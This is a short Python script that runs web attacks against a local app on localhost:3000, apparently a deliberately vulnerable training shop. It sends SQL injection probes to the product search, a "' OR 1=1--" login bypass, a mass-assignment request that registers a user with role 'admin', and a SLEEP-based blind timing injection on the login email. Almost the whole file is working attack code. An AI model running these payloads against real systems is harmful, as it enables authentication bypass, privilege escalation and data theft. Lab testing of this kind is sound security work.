# -*- coding: utf-8 -*-
import requests, time, urllib.parse as up
S = requests.Session(); S.headers.update({"User-Agent": "lab-test"})

def q(url):
    t = time.time()
    try:
        r = S.get(url, timeout=12, allow_redirects=False)
        return r.status_code, round(time.time() - t, 2), len(r.text), r.text[:120].replace("\n", " ")
    except Exception as e:
        return "ERR", 0, 0, str(e)[:80]

SQ = "'"
SLEEP = "apple'))-- -"
tests = [
    ("search-quote", "http://localhost:3000/rest/products/search?q=" + up.quote(SQ)),
    ("search-break", "http://localhost:3000/rest/products/search?q=" + up.quote(SLEEP)),
    ("prod-list",    "http://localhost:3000/api/Products"),
    ("prod-1",       "http://localhost:3000/api/Products/1"),
    ("feedbacks",    "http://localhost:3000/api/Feedbacks"),
    ("users-1",      "http://localhost:3000/api/Users/1"),
    ("basket-1",     "http://localhost:3000/api/BasketItems/1"),
]
for name, u in tests:
    print(name, q(u))

# login SQLi auth bypass
try:
    r = S.post("http://localhost:3000/rest/user/login", json={"email": "' OR 1=1--", "password": "x"}, timeout=12)
    print("login-sqli", r.status_code, "token" in r.text.lower(), r.text[:100].replace("\n", " "))
except Exception as e:
    print("login-sqli ERR", str(e)[:80])

# mass assignment on register
try:
    r = S.post("http://localhost:3000/api/Users", json={"email": "ma_p5@test.local", "password": "Passw0rd!1", "role": "admin"}, timeout=12)
    print("mass-assign", r.status_code, ("role" in r.text.lower()), ("admin" in r.text.lower()), r.text[:120].replace("\n", " "))
except Exception as e:
    print("mass-assign ERR", str(e)[:80])

# SLEEP-based blind timing on login email
try:
    t = time.time()
    r = S.post("http://localhost:3000/rest/user/login", json={"email": "x' OR SLEEP(5)-- -", "password": "x"}, timeout=20)
    print("login-sleep", r.status_code, round(time.time() - t, 2))
except Exception as e:
    print("login-sleep ERR", str(e)[:80])
